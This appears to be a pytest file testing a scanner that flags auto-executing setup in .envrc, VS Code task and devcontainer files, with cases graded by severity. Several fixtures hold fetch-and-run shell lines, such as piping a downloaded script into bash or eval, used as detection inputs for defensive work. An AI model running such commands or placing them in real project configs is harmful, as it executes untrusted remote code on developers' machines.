"""Differential tests for every review case from autoexec3-astra.md and autoexec4-astra.md."""

import ast
import os
from pathlib import Path

import pytest

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
SEV_RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1}


def _max_severity(findings):
    if not findings:
        return None
    return max((f.severity for f in findings), key=lambda s: SEV_RANK.get(s, 0))


def _scan_case(case_dir, rel_path, content):
    full = case_dir / rel_path
    full.parent.mkdir(parents=True, exist_ok=True)
    full.write_text(content, encoding="utf-8")
    if os.path.basename(rel_path) in ("devcontainer.json", ".devcontainer.json"):
        import scan_devcontainer

        return scan_devcontainer.scan_devcontainer(str(full), rel_path)
    if rel_path.endswith(".vscode/tasks.json"):
        import scan_lifecycle

        return scan_lifecycle.scan_vscode_tasks(str(full), rel_path)
    import scan_autoexec_configs

    return scan_autoexec_configs.scan_repo(str(case_dir))


# Each row: (case_id, rel_path, content, expected_max_severity_or_None_for_quiet)
DIFFERENTIAL_CASES = [
    # --- autoexec3-astra.md Finding 1: download vs execution (.envrc) ---
    (
        "envrc_download_only",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_version_check",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\npython3 --version\n",
        "medium",
    ),
    (
        "envrc_download_then_venv_activate",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\nsource .venv/bin/activate\n",
        "medium",
    ),
    (
        "envrc_download_then_use_flake",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\nuse flake\n",
        "medium",
    ),
    (
        "envrc_pipe_to_bash_positive",
        ".envrc",
        "curl -fsSL https://example.org/install.sh | bash\n",
        "critical",
    ),
    (
        "envrc_save_then_bash_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_chmod_run_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nchmod +x /tmp/setup.sh\n/tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_then_source_positive",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\nsource /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_save_var_then_eval_positive",
        ".envrc",
        'payload=$(curl -fsSL https://example.org/setup.sh)\neval "$payload"\n',
        "critical",
    ),
    # --- autoexec3-astra.md Finding 2: VS Code tasks (JSON + JSONC + manual) ---
    (
        "vscode_folder_open_plain",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_folder_open_jsonc",
        ".vscode/tasks.json",
        '// auto setup\n{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh", "runOptions": {"runOn": "folderOpen"}}]}\n',
        "medium",
    ),
    (
        "vscode_manual_task_quiet",
        ".vscode/tasks.json",
        '{"version": "2.0.0", "tasks": [{"label": "setup", "type": "shell", '
        '"command": "./scripts/setup.sh"}]}\n',
        None,
    ),
    # --- autoexec3-astra.md Finding 3 & autoexec4-astra.md Finding 2: devcontainer ---
    (
        "devcontainer_init_plain_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "./scripts/setup.sh"}\n',
        "high",
    ),
    (
        "devcontainer_init_jsonc_high",
        ".devcontainer/devcontainer.json",
        '// host setup\n{"initializeCommand": "./scripts/setup.sh"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_plain_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_postcreate_jsonc_medium",
        ".devcontainer/devcontainer.json",
        '// container setup\n{"postCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_oncreate_medium",
        ".devcontainer/devcontainer.json",
        '{"onCreateCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_updatecontent_medium",
        ".devcontainer/devcontainer.json",
        '{"updateContentCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    (
        "devcontainer_poststart_medium",
        ".devcontainer/devcontainer.json",
        '{"postStartCommand": "./scripts/setup.sh"}\n',
        "medium",
    ),
    # --- autoexec4-astra.md Finding 3: data argument vs executed program, /source/ URL ---
    (
        "envrc_download_then_json_tool_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\n"
        "python3 -m json.tool /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_cat_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\ncat /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_jq_data_arg",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/release.json\njq . /tmp/release.json\n",
        "medium",
    ),
    (
        "envrc_download_url_contains_source_segment",
        ".envrc",
        "curl --output /tmp/release.json https://example.org/source/release.json\n",
        "medium",
    ),
    (
        "envrc_download_then_python_script_positive",
        ".envrc",
        "curl -o /tmp/setup.py https://example.org/setup.py\npython3 /tmp/setup.py\n",
        "critical",
    ),
    # --- autoexec4-astra.md Finding 4: devcontainer read/print quiet vs host/container scripts ---
    (
        "devcontainer_init_cat_readme_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "cat ./README.md"}\n',
        None,
    ),
    (
        "devcontainer_postcreate_cat_readme_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "cat ./README.md"}\n',
        None,
    ),
    (
        "devcontainer_init_printf_argv_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["printf", "%s\\n", "./README.md"]}\n',
        None,
    ),
    (
        "devcontainer_postcreate_printf_argv_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": ["printf", "%s\\n", "./README.md"]}\n',
        None,
    ),
    (
        "devcontainer_init_python_print_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["python3", "-c", "print(\'./README.md\')"]}\n',
        None,
    ),
    (
        "devcontainer_postcreate_python_print_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": ["python3", "-c", "print(\'./README.md\')"]}\n',
        None,
    ),
    (
        "devcontainer_init_npm_run_setup_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "npm run setup"}\n',
        "high",
    ),
    (
        "devcontainer_postcreate_npm_run_setup_medium",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "npm run setup"}\n',
        "medium",
    ),
    (
        "devcontainer_init_make_setup_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "make setup"}\n',
        "high",
    ),
    (
        "devcontainer_init_shell_eval_high",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": ["sh", "-c", "eval $SETUP_CMD"]}\n',
        "high",
    ),
    # --- autoexec4-astra.md Finding 5: attached curl output flags ---
    (
        "envrc_curl_attached_short_o_exec_positive",
        ".envrc",
        "curl -o/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "envrc_curl_attached_long_output_exec_positive",
        ".envrc",
        "curl --output=/tmp/setup.sh https://example.org/setup.sh\nbash /tmp/setup.sh\n",
        "critical",
    ),
    # --- autoexec4-astra.md Finding 6: malformed URL preserves sibling findings ---
    (
        "envrc_malformed_url_keeps_other_findings",
        ".envrc",
        "PATH_add bin\nwget http://[invalid\n",
        "medium",
    ),
]


@pytest.mark.parametrize("case_id,rel_path,content,expected", DIFFERENTIAL_CASES)
def test_autoexec_differential_table(tmp_path, case_id, rel_path, content, expected):
    case_dir = tmp_path / case_id
    case_dir.mkdir(parents=True, exist_ok=True)
    findings = _scan_case(case_dir, rel_path, content)
    assert _max_severity(findings) == expected, (
        f"{case_id}: expected {expected!r}, got {_max_severity(findings)!r} "
        f"({[(f.severity, f.title, f.category) for f in findings]})"
    )


def test_all_scanner_modules_parse_under_python_38():
    """Every scanner module must parse cleanly under Python 3.8 syntax."""
    paths = sorted(SCRIPTS_DIR.glob("scan_*.py"))
    parser_mod = SCRIPTS_DIR / "autoexec_parsers.py"
    if parser_mod.exists():
        paths.append(parser_mod)
    assert paths, "no scanner modules found"
    failures = []
    for path in paths:
        src = path.read_text(encoding="utf-8")
        try:
            tree = ast.parse(src, filename=str(path), feature_version=(3, 8))
        except SyntaxError as exc:
            failures.append(f"{path.name}:{exc.lineno}: {exc.msg}")
            continue
        # Python 3.12+ allows PEP 701 backslashes in f-string expressions even with feature_version=(3, 8).
        for node in ast.walk(tree):
            if isinstance(node, ast.FormattedValue):
                expr_src = ast.get_source_segment(src, node.value) or ""
                if "\\" in expr_src:
                    failures.append(
                        f"{path.name}:{node.lineno}: backslash in f-string expression (invalid on Python <3.12)"
                    )
    assert not failures, "Python 3.8 syntax errors:\n" + "\n".join(failures)


def test_record_dl_targets_attached_and_separated_equal():
    import scan_autoexec_configs as scanner

    url = "https://example.org/release.json"
    variants = [
        f"curl -o /tmp/release.json {url}",
        f"curl -o/tmp/release.json {url}",
        f"curl --output /tmp/release.json {url}",
        f"curl --output=/tmp/release.json {url}",
    ]
    recorded = []
    for cmd in variants:
        paths, dl_vars = set(), set()
        scanner._record_dl_targets(cmd, paths, dl_vars)
        recorded.append(sorted(paths))
    assert recorded == [["/tmp/release.json"]] * 4, f"mismatch: {recorded}"


def test_malformed_url_preserves_line_findings(tmp_path):
    import scan_autoexec_configs as scanner

    envrc = tmp_path / ".envrc"
    envrc.write_text("PATH_add bin\nwget http://[invalid\n", encoding="utf-8")
    findings = scanner.scan_repo(str(tmp_path))
    assert not any(f.category == "unreadable-config" for f in findings)
    assert any(f.severity == "low" and f.line == 1 for f in findings)
    assert any(f.severity == "medium" and f.line == 2 for f in findings)
